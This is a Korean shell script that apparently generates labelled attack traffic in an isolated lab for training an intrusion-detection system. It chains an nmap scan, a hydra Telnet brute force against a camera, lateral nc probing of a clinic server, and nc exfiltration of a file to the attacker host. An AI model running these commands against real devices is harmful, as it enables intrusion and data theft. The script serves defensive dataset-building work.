#!/bin/sh
# WBS6 공격 트래픽 — 공격자 VM(attacker, 203.0.113.7)에서 실행한다.
# 격리된 가상 실습망 전용(실제 망·실제 기기를 향하지 않는다). 대상 주소는 이 실습망에 고정돼 있다.
# 정찰 -> 대입 -> 확산 -> 유출, 단계 사이 70초 쉼(시간창 1분이 안 섞이게).
# IDS 학습용 라벨이 될 4줄짜리 시각 기록(timelog)을 만든다.
#
# 실행:  RUN=A  sh attack.sh            (두 번째 녹화는 RUN=B)
set -u
RUN=${RUN:-A}
CAM=10.0.30.21; SRV=10.0.20.10; ME=203.0.113.7
PW=1234                                   # 카메라 Telnet (시나리오의 약한 비밀번호)
TL=~/timelog_attack.csv; : > "$TL"
row(){ echo "$RUN,$1,$2,$3,$4,$5,$6" >> "$TL"; }     # 녹화,시작,끝,단계,출발지,목적지,메모
gap(){ echo "  (70초 대기)"; sleep 70; }
# 카메라에 로그인해 카메라 쪽에서 명령을 실행한다(확산·유출은 장악한 카메라가 출발지).
on_cam(){ { sleep 1; echo admin; sleep 1; echo "$PW"; sleep 2; echo "$1"; sleep "${2:-5}"; echo exit; } | telnet "$CAM"; }

echo "[1/4] 정찰: 카메라 포트 스캔"
s=$(date +%s); nmap -Pn -p 1-1000 "$CAM"; e=$(date +%s)
row "$s" "$e" 정찰 "$ME" "$CAM" 공격-정찰
gap

echo "[2/4] 대입: 카메라 Telnet 비밀번호 대입"
printf '%s\n' 0000 1111 admin 1234 password > /tmp/pwlist      # 작은 목록, 정답 1234 포함
s=$(date +%s)
hydra -l admin -P /tmp/pwlist -f -t 1 -w 4 "telnet://$CAM" 2>/dev/null || true
e=$(date +%s)
row "$s" "$e" 대입 "$ME" "$CAM" 공격-대입
gap

echo "[3/4] 확산: 장악한 카메라에서 진료 서버 SSH 포트로 접속 시도"
s=$(date +%s)
on_cam "nc -w3 $SRV 22 </dev/null; echo done" 6
e=$(date +%s)
row "$s" "$e" 확산 "$CAM" "$SRV" 공격-확산
gap

echo "[4/4] 유출: 카메라에서 외부로 영상 흉내 파일 전송"
( nc -l -p 9000 > /tmp/exfil.bin 2>/dev/null & echo $! > /tmp/ncpid )
sleep 1; s=$(date +%s)
on_cam "nc -w5 $ME 9000 < /var/www/localhost/htdocs/stream.bin; echo sent" 7
e=$(date +%s)
kill "$(cat /tmp/ncpid 2>/dev/null)" 2>/dev/null || true
row "$s" "$e" 유출 "$CAM" "$ME" 공격-유출

echo
echo "=== 시각 기록 4줄 — 아래를 복사해 host의 녹화 폴더에 timelog.csv로 저장한다 ==="
cat "$TL"
echo "==="
echo "저장 위치 예:  ~/nids-lab/pcap/run_$RUN/timelog.csv"
